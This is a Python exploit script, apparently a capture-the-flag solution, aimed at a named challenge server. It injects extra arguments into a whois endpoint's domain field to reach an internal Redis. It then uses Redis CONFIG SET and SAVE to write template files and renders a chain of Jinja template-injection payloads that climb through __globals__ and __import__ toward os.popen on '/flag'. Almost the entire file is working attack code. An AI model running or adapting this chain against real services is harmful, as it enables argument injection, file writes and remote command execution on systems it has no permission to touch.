#!/usr/bin/env python3
import os, urllib.error, urllib.parse, urllib.request
from pathlib import Path

BASE = os.environ.get("CHAL_BASE", "http://e8fe605d01e94475a3eb418ecd20d9420.chal2.teagod.tech:8003").rstrip("/")
OUT = Path(__file__).resolve().parent / "request_chain"
OUT.mkdir(exist_ok=True)

PARAMS = {"a":"__class__","b":"__init__","c":"__globals__","d":"__getitem__","e":"os","f":"popen","g":"/flag","h":"read","i":"sys","j":"modules","k":"builtins","l":"__import__"}

def api(domain):
    req=urllib.request.Request(BASE+"/api/whois",data=urllib.parse.urlencode({"domain":domain}).encode(),headers={"Content-Type":"application/x-www-form-urlencoded","User-Agent":"codex-chain-probe"},method="POST")
    try:
        with urllib.request.urlopen(req,timeout=10) as r: return r.status,r.read().decode(errors="replace")
    except urllib.error.HTTPError as e: return e.code,e.read().decode(errors="replace")
    except Exception as e: return "EXC",repr(e)
def redis(cmd): return api(f"-h 127.0.0.1 -p 6379 {cmd}")
def render(name):
    q={"tpl":name}; q.update(PARAMS)
    try:
        with urllib.request.urlopen(BASE+"/render?"+urllib.parse.urlencode(q),timeout=10) as r: return r.status,r.read().decode(errors="replace")
    except urllib.error.HTTPError as e: return e.code,e.read().decode(errors="replace")
    except Exception as e: return "EXC",repr(e)

cases = {
 "s1":"{{request}}",
 "s2":"{{request|attr(request.args.a)}}",
 "s3":"{{request|attr(request.args.a)|attr(request.args.b)}}",
 "s4":"{{request|attr(request.args.a)|attr(request.args.b)|attr(request.args.c)}}",
 "s5":"{{request|attr(request.args.a)|attr(request.args.b)|attr(request.args.c)|attr(request.args.d)(request.args.e)}}",
 "s6":"{{request|attr(request.args.a)|attr(request.args.b)|attr(request.args.c)|attr(request.args.d)(request.args.i)}}",
 "s7":"{{request|attr(request.args.a)|attr(request.args.b)|attr(request.args.c)|attr(request.args.d)(request.args.k)}}",
 "s8":"{{request|attr(request.args.a)|attr(request.args.b)|attr(request.args.c)|attr(request.args.d)(request.args.l)(request.args.e)}}",
}
lines=[]
redis("FLUSHDB"); redis("CONFIG SET dir /app/tpl")
for name,payload in cases.items():
    lines.append(f"### {name} {payload}\n")
    for cmd in [f"CONFIG SET dbfilename {name}.tpl", f"SET {name} {payload}", "SAVE"]:
        st,out=redis(cmd); lines.append(f"{cmd} => {st} {out[:200]}\n")
    st,body=render(name); (OUT/f"{name}.body").write_text(body,errors="replace")
    lines.append(f"render {st}\n{body[:2500]}\n")
print("".join(lines))
(OUT/"summary.txt").write_text("".join(lines),errors="replace")
